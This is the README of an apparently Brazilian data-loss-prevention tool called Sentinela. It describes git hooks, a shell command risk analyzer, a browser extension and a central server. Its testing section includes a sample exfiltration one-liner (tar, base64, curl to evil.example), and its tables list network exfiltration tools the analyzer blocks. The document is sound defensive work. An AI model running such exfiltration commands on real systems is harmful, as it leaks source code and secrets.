# Sentinela DLP

Monitoramento, detecção e **prevenção** de exfiltração de dados (código-fonte, credenciais, dados pessoais/LGPD) a partir das estações de trabalho, com correlação central, alertas e playbooks de respostas.

| Documento | Para quê |
|---|---|
| [docs/TESTE-LOCAL.md](docs/TESTE-LOCAL.md) | Piloto na sua máquina e na de colegas, sem root (`scripts/dev.sh`) |
| [docs/IMPLANTACAO.md](docs/IMPLANTACAO.md) | Implantação corporativa em fases |
| [docs/RUNBOOK.md](docs/RUNBOOK.md) | O que o analista faz com cada alerta |
| [docs/arquitetura.html](docs/arquitetura.html) | Mapa de arquitetura (fluxos, portas, regras e pontos de atenção) |
| [docs/CONTEXTO.md](docs/CONTEXTO.md) | Contexto do projeto: objetivo, decisões, estado atual e próximos passos |
| [CLAUDE.md](CLAUDE.md) | Regras do projeto para o Claude Code e os subagentes |

## O problema

A empresa não tinha visibilidade de quando uma máquina faz `git push`, nem de tentativas de levar código ou credenciais para fora. Também não havia como impedir que alguém copiasse um CPF ou uma senha e colasse numa IA ou num site de compartilhamento, nem bloquear comandos de terminal que transferem dados confidenciais.

## O que ele resolve

| Gargalo | Como o Sentinela trata | Modo |
|---|---|---|
| `git push` para repositório pessoal/não aprovado | Hook global `pre-push` valida o remote contra a allowlist da org | **bloqueia** |
| Segredo/PII comitado ou enviado no push | Varre só as linhas novas dos commits que vão sair (chaves de nuvem, tokens, chaves privadas, `.env`, CPF/CNPJ/cartão) | **bloqueia** |
| Terminal: `scp`, `curl -T`, `nc`, `rclone`, `gh gist`, `aws s3 cp`, `/dev/tcp`, base64 + pipe, túneis... | Analisador de risco antes da execução (bash, zsh, PowerShell) | **bloqueia** / alerta |
| Scripts, `sh -c`, cron, IDE (não passam pelo shell) | Watcher de processos reavalia todo processo novo e encerra os de exfiltração | **encerra** o processo |
| Colar CPF, senha, chave ou código em IA (ChatGPT, Claude, Gemini, Copilot...) ou pastebin | Extensão de navegador intercepta colar/arrastar/upload/Enter/Enviar antes do site | **bloqueia** |
| Colar em apps desktop (ChatGPT app, Telegram, WhatsApp, Discord) | Agente limpa o clipboard sensível quando esses apps ganham foco | **bloqueia** |
| Arquivo sensível aberto por processo com conexão externa; pico de upload; pendrive | Watcher de rede/dispositivos | alerta + triagem |
| Repositório tornado público, clonagem em massa, bypass do push protection | Encaminhador do audit log do GitHub + endurecimento da org | alerta / previne no servidor |
| Agente desligado ou hooks removidos | Heartbeat + verificação de integridade | alerta |
| Detectar e reagir | Regras de correlação (evento único, limiar, sequência), risco por host, Slack/Teams/e-mail/webhook/syslog, lockdown remoto com ou sem aprovação | SOAR leve |

## Arquitetura

```
 ESTAÇÃO (Linux / Windows / macOS)                                   SERVIDOR CENTRAL (Docker)
 ┌──────────────────────────────────────────────────┐               ┌───────────────────────────────────┐
 │ Hooks git (pre-push/pre-commit) ──┐               │               │ API FastAPI  (/api/v1/...)        │
 │ Hooks shell (bash/zsh/pwsh) ──────┤ CLI sentinela │               │  ├─ ingestão + dedup               │
 │                                   ▼               │   HTTPS       │  ├─ motor de regras (rules.yaml)  │
 │                        spool local (offline-safe) │──eventos────▶ │  ├─ playbooks (playbooks.yaml)    │
 │ Agente (serviço root)  ───────────┘               │               │  ├─ política central (policy.yaml)│
 │   ├─ processos / rede / USB / integridade         │◀─política─────│  ├─ fila de comandos (lockdown)   │
 │   └─ comandos remotos: lockdown, triage, ...      │◀─comandos─────│  └─ console web                   │
 │ Agente (sessão do usuário): clipboard             │               │ alerts.jsonl / syslog CEF ──▶ SIEM│
 └──────────────────────────────────────────────────┘               └──────────▲──────────▲─────────────┘
 Extensão Chrome/Edge (MV3) ────────────── eventos ──────────────────────────────┘          │
 GitHub audit log forwarder / Wazuh ─────── eventos ────────────────────────────────────────┘
```

Princípios de projeto:

- **O dado sensível nunca sai da máquina.** Eventos levam só um preview mascarado (`ghp_********89 (len=40)`) e um fingerprint HMAC-SHA256. O mesmo CPF visto no clipboard e colado no ChatGPT gera o mesmo fingerprint, então o servidor correlaciona sem conhecer o valor. Isso é minimização de dados, em linha com a LGPD. Exceção conhecida: o texto do comando em eventos de terminal (ver pendências).
- **Defesa em camadas.** Um insider determinado com privilégio de administrador burla qualquer agente de usuário. Por isso há quatro camadas: shell (usabilidade), processo (pega scripts), rede/servidor (GitHub push protection, proxy) e detecção de adulteração (heartbeat/integridade).
- **Offline-first.** Hooks gravam no spool local e não dependem de rede (latência zero no shell). O agente envia quando houver conexão. Fora da rede, o bloqueio local continua valendo.
- **Identidade por host.** Cada agente se registra (`enroll`) e recebe um token próprio. O servidor ignora o `host` declarado no payload, então um host comprometido não se passa por outro.

### Com o que ele se conecta

O Sentinela não envia telemetria para terceiros. Todas as conexões de saída estão abaixo; as de notificação e automação só acontecem se você configurar a URL.

| Origem | Destino | Para quê |
|---|---|---|
| Agente | Servidor Sentinela (`/api/v1/enroll`, `events`, `policy`, `agents/{host}/commands`) | Registro, eventos, política, comandos remotos, heartbeat |
| Extensão | Servidor Sentinela (`/api/v1/events`, `/api/v1/policy/browser`) | Eventos e política do navegador |
| Servidor | Slack, Teams, webhook, SMTP, syslog (CEF) | Notificações (`notify_secops`) |
| Servidor | URLs dos playbooks `http` (IdP, ITSM) | Automação (exemplos vêm desligados) |
| Encaminhador GitHub | `api.github.com` (audit log) → Servidor Sentinela | Eventos GH-* |
| Wazuh (integração e active response) | Servidor Sentinela | Eventos externos e lockdown |
| `harden-org.sh` | `api.github.com` | Configuração da org (execução manual) |

## Componentes

### Detecção de conteúdo (`sentinela/detectors.py`, espelhado em `browser-extension/detectors.js`)

- **20 padrões**: CPF e CNPJ com dígito verificador (inclusive o CNPJ alfanumérico de 2026), cartão de crédito (Luhn + prefixo do emissor), chave privada, AWS (access e secret), GCP service account, Azure Storage, GitHub, GitLab, Slack (token e webhook), Stripe, OpenAI, Anthropic, Google API, npm, JWT, connection string de banco e atribuição de senha (com filtro de placeholder e entropia).
- Além disso: heurística de código-fonte, marcadores corporativos configuráveis (`CONFIDENCIAL`, `USO INTERNO`...), `bulk_pii` para PII em massa e nomes de arquivo sensíveis (`.env`, `id_rsa`, `credentials`, `.pem`...).
- Python e JavaScript usam os mesmos tipos, validadores e normalização do fingerprint (teste de paridade).

### Analisador de comandos (`sentinela/commands.py`)

Pontua o risco de cada comando (alerta ≥ 40, bloqueio ≥ 70). Entende encadeamento (`;`, `&&`, `|`), `$()`, crases, `bash -c` e `eval`, além de PowerShell. Cobre curl/wget, scp/rsync/sftp/ftp, smbclient, nc/socat, ssh, git (remote não aprovado, `push --no-verify`, alteração de `hooksPath`), gh, aws/gsutil/gcloud/az/azcopy, rclone, P2P (croc, magic-wormhole, onionshare), túneis (ngrok, cloudflared), e-mail, adulteração do próprio Sentinela, `/dev/tcp`, exfiltração por DNS e `http.server`. Destinos em pendrive (`/media`, `/Volumes`, unidades D–Z) são tratados como externos.

### Hooks

- **Git** (`hooks/git/`): `pre-push` (remote + segredos nos commits que saem) e `pre-commit`, mais hooks de encadeamento que chamam os hooks locais de cada repositório. Instalados via `core.hooksPath`.
- **Shell** (`hooks/shell/`): bash (trap DEBUG), zsh (widget accept-line) e PowerShell (PSReadLine). Um pré-filtro por palavra-chave evita chamar o analisador em comandos comuns; medido em ~94 ms do Enter à execução num zsh com oh-my-zsh.

### Agente (`sentinela/agent/`)

- Papéis: `--role system` (root: processos, rede, USB, integridade, comandos remotos), `--role user` (sessão gráfica: clipboard) e `--role full` (os dois, para teste).
- Watchers: clipboard (Windows, macOS, Wayland, X11), processos (polling de 0,5 s, encerra processos de exfiltração), rede/egress e mídia removível.
- Comandos remotos: `lockdown`, `unlock`, `clear_clipboard`, `kill_process`, `refresh_policy`, `triage`.
- Política efetiva: padrão ← `agent.yaml` ← política central ← lockdown.

### Servidor (`sentinela/server/`)

- API FastAPI com SQLite (WAL), tokens por tipo (admin, enroll, ingest do navegador/GitHub/Wazuh) e token próprio por host.
- **24 regras** em `config/rules.yaml`, nas famílias GIT, CMD, TAMPER, DATA, NET, CORR, GH e EXT. Tipos: evento único, limiar (com contagem de valores distintos) e sequência, com supressão de duplicatas.
- **7 playbooks** em `config/playbooks.yaml`: `notify_log`, `notify_secops`, `triage_host`, `contain_host`, `contain_host_approval`, e os exemplos desligados `disable_user_idp` e `open_ticket`. Passos podem exigir aprovação no console.
- Risco por host (meia-vida de 24 h), detecção de agente silencioso, trilha de auditoria, `alerts.jsonl`/`events.jsonl` para SIEM.
- Console web (`/`): alertas, hosts, eventos, auditoria; lockdown, triagem e aprovação de passos.

<details>
<summary>Rotas da API</summary>

| Método | Rota | Quem chama |
|---|---|---|
| GET | `/healthz` | qualquer um |
| POST | `/api/v1/enroll` | agente (token de registro) |
| POST | `/api/v1/events` | agente, extensão, integrações |
| GET | `/api/v1/policy`, `/api/v1/policy/browser` | agente, extensão |
| GET/POST | `/api/v1/agents/{host}/commands`, `.../{cid}/ack` | agente (só o próprio host) |
| GET | `/api/v1/stats`, `alerts`, `alerts/{id}`, `events`, `hosts`, `commands`, `rules`, `audit` | admin |
| POST | `/api/v1/alerts/{id}/status`, `alerts/{id}/approve/{playbook}/{step}` | admin |
| POST | `/api/v1/hosts/{host}/commands`, `hosts/{host}/lockdown`, `hosts/{host}/revoke` | admin |
| POST | `/api/v1/playbooks/{name}/run`, `/api/v1/reload` | admin |

</details>

### Extensão Chrome/Edge (`browser-extension/`)

Manifest V3. Intercepta colar, arrastar, seleção de arquivo, Enter, clique em Enviar e submit de formulário nos sites de IA e de compartilhamento, antes do site receber o conteúdo. Arquivos de texto são lidos e reenviados ao site se estiverem limpos. Configuração por política gerenciada (GPO/Intune/MDM, `deploy/browser-policy/`) ou, no teste local, pela página de opções (servidor, token, modo, severidade mínima de bloqueio e botão "Testar conexão").

### CLI `sentinela`

| Comando | Uso |
|---|---|
| `check-command --stdin` | Avalia um comando (saída 0 permitido, 1 bloqueado, 2 alerta) |
| `git-hook pre-push\|pre-commit` | Chamado pelos hooks git |
| `scan CAMINHO [--json] [--fail-on SEV]` | Varre arquivos atrás de segredos e PII (útil em CI) |
| `agent --role full\|system\|user` | Roda o agente |
| `status` | Estado local: modo, lockdown, fila de eventos, allowlists |
| `lockdown on\|off` | Lockdown local |
| `export-domains --kind ...` | Exporta listas de domínios (proxy, firewall) |
| `install-hooks` | Instala os hooks (uso corporativo) |

### Integrações (`integrations/`)

- **GitHub**: `audit_log_forwarder.py` (audit log da org → eventos GH-*) e `harden-org.sh` (secret scanning e push protection em todos os repositórios, bloqueio de repositórios públicos e forks de privados).
- **Wazuh**: regras (IDs 100700–100721), coleta de `alerts.jsonl`, integração de saída e active response de lockdown.
- **auditd** (telemetria de execução e acesso a credenciais) e **Squid** (bloqueio de domínios de exfiltração no proxy).

## Como rodar

### Piloto local (sem root, sem Docker)

```bash
scripts/dev.sh setup --allow 'gitlab.suaempresa.com/*' --allow 'github.com/sua-org/*' --domain suaempresa.com
scripts/dev.sh up              # servidor (porta 8443) + agente
scripts/dev.sh hooks-install   # hooks de git e do shell para o seu usuário
scripts/dev.sh demo            # cenários de teste; nada é executado nem enviado
scripts/dev.sh console         # URL e tokens
scripts/dev.sh extension       # prepara a extensão para "Carregar sem compactação"
```

Colegas: `scripts/dev.sh pack` gera o pacote (sem `.venv`, tokens ou dados); na máquina deles, `scripts/dev.sh join --server http://IP:8443 --enroll-token TOKEN` e `hooks-install`. Outros comandos: `status`, `logs`, `mode monitor|enforce`, `down`, `hooks-uninstall`, `reset`. Detalhes, diferenças em relação à produção e rede do WSL2 em [docs/TESTE-LOCAL.md](docs/TESTE-LOCAL.md).

### Testes

```bash
python3 -m venv .venv && .venv/bin/pip install -e ".[server,dev]"
.venv/bin/python -m pytest -q                              # 124 testes (inclui push real no git e hook do bash)
node --test browser-extension/tests/detectors.test.js      # 6 testes da extensão
echo 'tar czf - src | base64 | curl -d @- https://evil.example' | .venv/bin/sentinela check-command --stdin
```

### Produção

`docker compose --env-file .env -f deploy/docker-compose.yml up -d` no servidor, `deploy/install-agent.sh` (Linux) ou `deploy/install-agent.ps1` (Windows; macOS ainda sem instalador) nas estações, e a extensão por política de navegador. Plano em fases em [docs/IMPLANTACAO.md](docs/IMPLANTACAO.md).

## Estrutura

```
sentinela/
  detectors.py      detectores de conteúdo, redact e fingerprint
  commands.py       analisador de risco de comandos, allowlists de git/domínios/buckets
  gitscan.py        pre-push / pre-commit
  policy.py         política efetiva, caminhos, spool de eventos
  cli.py            comando `sentinela`
  agent/            daemon, cliente HTTP, clipboard/janela ativa, watchers
  server/           API, SQLite, regras, playbooks/notificadores, console web
hooks/              git (pre-push, pre-commit, encadeamento) e shell (bash, zsh, PowerShell)
browser-extension/  extensão MV3, página de opções, schema de política gerenciada, testes
config/             server.yaml, policy.yaml, rules.yaml, playbooks.yaml, agent.yaml
integrations/       github, wazuh, auditd, proxy (squid)
deploy/             Dockerfile, compose, instaladores, systemd, políticas de navegador
scripts/dev.sh      ambiente de teste local
docs/               TESTE-LOCAL, IMPLANTACAO, RUNBOOK, CONTEXTO, arquitetura.html
tests/              detectores, comandos, git (push real), servidor, hooks/CLI, agente, paridade Python↔JS
.claude/agents/     subagentes do Claude Code para desenvolver o projeto
local/              (gerado, fora do git) tokens e dados do teste local
```

## Desenvolvimento com Claude Code

O `CLAUDE.md` traz as regras que não podem ser quebradas (dado bruto nunca sai, paridade Python↔JS, hooks rápidos e offline, monitor nunca bloqueia, agente fail-safe, servidor confia na credencial, desvio encontrado vira teste). Em `.claude/agents/` há 8 subagentes; peça pelo nome, por exemplo "use o evasion-tester no analisador de comandos".

| Subagente | Área |
|---|---|
| `detection-engineer` | Detectores, falsos positivos, paridade Python↔JS |
| `evasion-tester` | Procura desvios nos próprios controles e os transforma em testes (somente texto, destinos fictícios) |
| `endpoint-agent-engineer` | Agente, hooks, instaladores, multiplataforma |
| `server-engineer` | API, banco, regras, playbooks, console, Docker |
| `browser-extension-engineer` | Extensão e compatibilidade por site |
| `soc-content-engineer` | Regras, playbooks, política, Wazuh, runbook |
| `security-privacy-reviewer` | Revisão de segurança e LGPD (somente leitura) |
| `docs-maintainer` | Documentação fiel ao código |

## O que já foi validado

- 124 testes Python e 6 testes da extensão passando.
- Hook do zsh num terminal real (PTY), com oh-my-zsh: bloqueia o comando perigoso, deixa passar os comuns.
- Fluxo completo com servidor e agente reais: registro, eventos, alertas, playbook de triagem, lockdown pelo console aplicado em ~1 s e `scp` bloqueado durante o lockdown.
- Piloto local no WSL2: demo com 6/6 comandos de exfiltração bloqueados, push com chave AWS e push para repositório pessoal bloqueados, alertas no console; o Windows alcança o servidor no WSL.

**Ainda não testado:** instalador Windows (macOS não tem instalador; o código do agente tem suporte), extensão num navegador real, build Docker, nomes de ações do audit log do GitHub (`repo.access`, `repo.download_zip`, bypass).

## Pendências

- **Comando cru no evento**: `details.command` em eventos de terminal leva a linha inteira, que pode conter um token. Mascarar os achados antes de gravar.
- **Spool apagável offline**: o usuário pode apagar eventos do spool (permissão 1733) enquanto está fora da rede. Mover para uma fila protegida pelo serviço root.
- **Heartbeat offline**: o servidor não distingue "máquina fora da rede" de "agente removido" (TAMPER-002). Enviar duração offline e eventos acumulados ao reconectar.
- **Opcional**: ingestão acessível pela internet com mTLS (ou VPN sempre ligada) e lockdown automático após X horas offline.

## Limitações conhecidas (leia antes de implantar)

- **Ninguém deve ser administrador local da própria máquina.** Com admin, o usuário remove qualquer agente. O Sentinela detecta (agente silencioso, integridade), mas não impede.
- Repositórios com `core.hooksPath` local (ex.: husky) ignoram o hook global. O agente detecta e reporta esses repositórios (regra GIT-003), e o push protection do GitHub cobre no servidor. Para husky, adicione `sentinela git-hook pre-push "$@"` ao hook do projeto.
- `git push --no-verify` pula hooks. O shell e o watcher de processos bloqueiam o comando, mas o controle definitivo é o **push protection + allowlist de org no GitHub** (`integrations/github/harden-org.sh`).
- O watcher de processos faz polling (0,5 s). Processos muito curtos podem escapar e ficam a cargo do auditd/Wazuh (telemetria). Para bloqueio em kernel, use um EDR com eBPF/minifiltro.
- A extensão não lê PDF/DOCX/XLSX enviados. Ela bloqueia por nome/extensão e lê arquivos de texto. Para documentos Office, use rotulagem (Microsoft Purview) se tiver M365 E5.
- No WSL, o agente não enxerga a área de transferência do Windows; a extensão cobre o navegador.
- Captura de tela, foto do monitor e digitação manual de pequenos trechos não são cobertas por nenhum DLP de endpoint.
- Detecção de dados sem padrão (ex.: segredo comercial em prosa) depende dos `custom_markers` da política.
